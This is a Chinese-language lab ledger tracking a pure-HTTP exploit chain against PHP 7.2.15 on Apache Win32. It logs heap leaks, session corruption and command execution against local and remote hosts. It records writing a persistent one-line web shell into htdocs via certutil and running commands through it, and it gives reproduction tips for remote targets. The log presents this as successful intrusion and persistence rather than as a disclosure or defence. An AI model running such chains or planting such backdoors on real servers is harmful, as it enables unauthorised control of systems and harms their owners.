# PHP2Shell 实验总账

目标：PHP 7.2.15 x86 ZTS / Apache Win32（本地 `127.0.0.1:8080` 同构建副本；远端 `EQ59@100.64.0.6` 同构建副本；历史远端 `10.1.175.238/test.php`）。
纪律：只有新生成并可读回的结果才记为成功；调试器/已知地址的结果单独标注，不能外推到纯 HTTP 或远端。详细结论见 `docs/FINDINGS_2026-12-20.md` 与 `docs/PURE_HTTP_SHELL_2026-12-20.md`。

说明：表中 `evidence/e115–e119` 与文档已随仓库提交；其余 `win/*.out.txt`、`evidence/b1_*`、`evidence/leak_*` 等为本地工作区原始日志（体积大，未提交）。

## 当前结论

- **远端 shell：`[OK]`（新远端）。** `EQ59@100.64.0.6` 上用 `win/e94_chain.py --no-debugger --use-leak-h` 纯 HTTP 取得命令执行（r4 `MARKER ...\rverify b'remote-ok\r\n'`），并落盘 27 B `htdocs/z.php`，`z.php?0=system&1=whoami` 返回 `desktop-0nca0io\eq59`。关键前置：htdocs 根必须有 `trig.php`（`session_start()` 预热），否则 B1 后 worker 崩。详见 `docs/REMOTE_100_64_0_6_2026-12-21.md`。
- **旧远端 `10.1.175.238`：未取得。** 2026-12-20 16:01 UTC 不可达（80/3 s 超时）；2026-12-19 05:30 UTC 曾返回 200 phpinfo。与本条的新远端 `100.64.0.6` 无关。
- **本地纯 HTTP shell：`[OK]`。** `win/e94_chain.py --use-leak-h --no-debugger` 完成 A1/B1 纯 HTTP 泄漏、A2 65 MB OOM、B2 carrier，并以纯 HTTP 写入 `htdocs/z.php`。
- **驻留入口：** `http://127.0.0.1:8080/z.php?0=system&1=<cmd>`，内容 27 B：`<?php $_GET[0]($_GET[1]);?>`；Apache 重启后仍可执行。

## 已核实条目

| 时间 | 阶段 | 状态 | 结果摘要 | 证据 |
|---|---|---|---|---|
| 2026-12-14 | 旧配置本地 RCE（4M/8M） | `[OK-oldconfig]` | 8000 个 A 的 `session.name`、`/cons/trig.php`、1001 filler、4000×175 B，连续 5/5 写出 marker | `evidence/VERIFICATION.md` |
| 2026-12-18 | 128M 调试器链 | `[OK-local-debug]` | 调试器给出的 `chunk/base` 下 `ref_off=0x98` 命中 `ZIF_SYSTEM`、`PHP_EXEC_EX`（`whoami>r18`） | `win/ref38_testphp_fixed.out.txt` |
| 2026-12-19 05:30 UTC | 远端可达性 | `[OK-recon]` | `GET http://10.1.175.238/test.php` 返回 200，`Apache/2.4.65 (Win32) PHP/7.2.15` | `evidence/target_phpinfo_current.html` |
| 2026-12-20 | e59（ob=0 根 `.htaccess`） | `[OK]` | 响应 200 + 64,676,830 B；`Set-Cookie` 为真实 26 字符 SID（未覆盖） | `win/b1_e59_e26flush.out.txt`、`evidence/b1_e59_raw_b.bin` |
| 2026-12-20 | e62（全局 php.ini flush） | `[X]` | A1 OOM 尺寸 4096→65536，悬垂 `PS(id)` 丢失 | `win/b1_e62_iniflush.out.txt` |
| 2026-12-20 | e67（8081 vhost ob=0） | `[X]` | `PANIC +0x11286`；`PS.id` 与伪造头未命中 | `win/b1_e67_vhost8081.out.txt` |
| 2026-12-20 | e68 / e70（fake-len 0x100 / 0x2000） | `[X]` | 崩溃点均为 `+0xf825`、`edx=1`，与 B1 参数无关；e70 的 B1 请求在 access log 无条目 | `win/b1_e68_len256.out.txt`、`win/b1_e70_apachelog.out.txt` |
| 2026-12-20 | e69（`FAKE_TI=0x606`） | `[X]` | interned 假设否定：仍在 `+0xf825` 崩溃 | `win/b1_e69_interned.out.txt` |
| 2026-12-20 | e71（A1 后普通 GET） | `[OK]` | A1 单独不污染堆：`GET /test.php` 200 / 114,406 B，`GET /blank.php` 200 | `win/b1_e71_a1thenplain.out.txt` |
| 2026-12-20 | e78/e80（ob=0，burners=21，data_start=0x1010） | `[OK]` | A1 悬垂 `PS(id)` 保留；`Set-Cookie` 越界读 8192 B 进入客户端，`URLCALL len=8192 ×3` | `win/b1_e80_ob0_bu21_ds1010.out.txt` |
| 2026-12-20 | e81（`fake-len=0xF0000`） | `[OK]` | `Set-Cookie` 解码 983,040 B 进入客户端 | `win/b1_e81_ob0_leakf0000.out.txt`、`evidence/leak_e81_cookie.bin` |
| 2026-12-20 | e94 及后续（纯 HTTP 驱动） | `[OK]` | 无调试器完整链：A1→B1 泄漏→反解 `base`/`A2_H`→A2→B2→命令执行；随后写出 `z.php` | `docs/PURE_HTTP_SHELL_2026-12-20.md` |
| 2026-12-20 15:37–15:40 UTC | e115–e118 驻留 shell | `[OK]` | `whoami`/`hostname`/`cd`；Apache 重启后 `whoami` 仍成功；写 `probe.txt` 经 HTTP 读回 `shell-ok\r\n` | `evidence/e115_shell_*.bin`、`evidence/e116_after_restart_whoami.bin`、`evidence/e117_shell_call.bin`、`evidence/e118_shell_write_http.bin` |
| 2026-12-20 16:00 UTC | e119 仓库脚本复跑 | `[OK]` | `LEAK base=0x70d90000`、`CAND_H=0x3691408`、`A2 H=0x3691408 chunk=0x3600000 off=0x91408 ref_off=0x38`、`B2 RESP 378 ... 200 OK`、`MARKER ... pverify b'verify-ok\r\n'` | `evidence/e119_pure_http_verify.txt` |
| 2026-12-20 16:01 UTC | 远端复查 | `[recon]` | `10.1.175.238:80` TCP 3.01 s 超时；`10.1.175.254:80` 开放；本机 WLAN `10.2.65.17` | 本文件 / `docs/STATUS_2026-12-20.md` |
| 2026-12-20 | 远端 100.64.0.6 环境一致性 | `[OK]` | `php7ts.dll` SHA256 `B5B6D2CB…3A40E08`、`php.ini` SHA256 `3B5896BB…C70C2511` 与本地相同；`.htaccess` 内容相同；phpinfo 除路径/env 外一致 | `docs/REMOTE_100_64_0_6_2026-12-21.md` §2 |
| 2026-12-20 | 远端路径等长对照（修复前） | `[X]` | 目录搬到 40 字符路径仍 B1 后 worker 重启（`10864 → 4212`） | `evidence/remote_pidprobe2_before_trig.txt` |
| 2026-12-20 | 本地用远端 51 个 env 变量（修复前假设对照） | `[X]` | 本地 PID `17184` 稳定存活，环境变量集合不是决定因素 | `win/env_probe.py`、`win/env_local.json`、`win/env_remote.json` |
| 2026-12-20 | 远端补 `trig.php` 预热 | `[OK]` | `pidprobe3`：`PID0 8712` → B1 后 `8712` 稳定；B1 响应 2,925,950 B；泄漏 `hits=86`、`ht_off=971136` | `evidence/remote_pidprobe3_after_trig.txt` |
| 2026-12-20 17:11 UTC | 远端 r4（marker） | `[OK]` | `MARKER ...\Apache24\rverify b'remote-ok\r\n'`；`B2 RESP 378` | `evidence/remote_r4_run.txt` |
| 2026-12-20 | 远端 r5/r6（落盘 z.php） | `[OK]` | `certutil -decode c84 ..\..\htdocs\z.php` 成功；`htdocs/z.php` 27 B = `<?php $_GET[0]($_GET[1]);?>` | `evidence/remote_r5_run.txt`、`evidence/remote_r6_run.txt` |
| 2026-12-20 | 远端驻留 shell 读回 | `[OK]` | `z.php?0=system&1=whoami` → `desktop-0nca0io\eq59`；`hostname` → `DESKTOP-0NCA0IO`；`echo zprobe>zprobe.txt` 成功 | `docs/REMOTE_100_64_0_6_2026-12-21.md` §5、`win/zverify.py` |
| 2026-12-20 17:35 UTC | 远端 r7（无调试器复验） | `[OK]` | `--tag r7 --no-debugger --use-leak-h`：无调试器进程、`rd.out.txt` 未触碰；`LEAK base=0x72f70000 hits=86`；`A2 H=0x2891408`（与 r4 的 `0x2091408` 不同，证明来自当次泄漏反解）；`B2 RESP 378`；`MARKER ...\r7verify b'r7-ok\r\n'` | `evidence/remote_r7_run.txt` |

## 失败归因（可复用）

1. **不要把 OOM/500 当 shell。** A1 只证明悬垂全局存在；必须拿到可读回的命令副作用。
2. **不同配置的旧成功链不能直接套用。** 4M/8M、8000 A `session.name`、`/cons/trig.php` 与 128M/`PHPSESSID`/`/test.php` 的堆布局不同。
3. **调试器链的成功真实但不可直接远程复用。** `main_chunk`/`php7ts` 基址来自 `dbg_rearm.py`；纯 HTTP 链必须自己泄漏并反解。
4. **flush 配置必须在根 `.htaccess` 且与 A1 形状配套。** 否则要么泄漏发不出去，要么 A1 悬垂 `PS(id)` 丢失，要么 `+0x11286` 断言。
5. **B2 命令副作用有竞态。** worker 执行命令后仍会在 `+0xf825` 崩溃；必须核对目标文件时间戳/内容。
6. **每次失败保留原始日志与参数，不覆盖旧证据。**
7. **远端复现前先核对“预热形状”。** `remote_shape.start_httpd()` 探活 `GET /trig.php` 会执行 `session_start()`；远端 htdocs 缺 `trig.php` 时探活 404，A1 成为 worker 的第一个 session 请求，B1 随后在 `zend_ini_deactivate` 崩溃（`+0x49d07`，ini entry `0xffffffff`），并因 worker 重启导致泄漏反解的 `A2_H` 失效。部署脚本必须把 `trig.php` 一并复制。

## 机器可读记录

本地工作区另有 `docs/experiments.jsonl`（原始逐条实验记录，未随本仓库提交）。
